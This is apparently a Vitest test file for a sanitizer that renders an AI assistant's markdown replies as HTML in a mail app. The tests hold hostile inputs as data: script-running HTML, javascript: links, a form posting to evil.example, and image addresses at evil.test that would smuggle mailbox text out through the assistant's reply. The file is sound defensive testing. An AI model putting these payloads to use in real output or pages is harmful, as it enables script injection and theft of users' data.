// @vitest-environment jsdom
import { describe, expect, it } from 'vitest';
import { markdownToHTML, stripMarkdown } from './markdown';

// The assistant's replies render as HTML in the app itself, and its text can echo mail it read.
// Markdown formatting survives; anything active does not.

describe('markdownToHTML', () => {
	it('renders markdown', () => {
		const html = markdownToHTML('**bold** and a [link](https://faral.io)\n\n- one\n- two');
		expect(html).toContain('<strong>bold</strong>');
		expect(html).toContain('href="https://faral.io"');
		expect(html).toContain('<li>one</li>');
	});

	it('drops raw HTML that would run script, and javascript: links', () => {
		const html = markdownToHTML(
			'hi <img src=x onerror=alert(1)> <script>alert(2)</script> [x](javascript:alert(3)) ' +
				'<form action="https://evil.example"><input></form>'
		);
		expect(html).not.toContain('onerror');
		expect(html).not.toContain('<script');
		expect(html).not.toContain('javascript:');
		expect(html).not.toContain('<form');
	});

	it('drops a style block, which would restyle the app around it', () => {
		expect(markdownToHTML('<style>body{display:none}</style>text')).not.toContain('<style');
	});
});

describe('markdownToHTML and images', () => {
	it('fetches no image: an address in the answer cannot carry text out of the app', () => {
		for (const text of [
			'![x](https://evil.test/x.png?q=secret-from-the-mailbox)',
			'<img src="https://evil.test/x.png">',
			'<div style="background:url(https://evil.test/x.png)">a</div>'
		]) {
			expect(markdownToHTML(text), text).not.toContain('evil.test');
		}
	});

	it('keeps a link the user has to click', () => {
		expect(markdownToHTML('[site](https://example.test/)')).toContain(
			'href="https://example.test/"'
		);
	});
});

describe('stripMarkdown', () => {
	it('keeps the text and drops the markers', () => {
		expect(stripMarkdown('**a** _b_ `c` [d](https://e)')).toBe('a b c d (https://e)');
	});
});
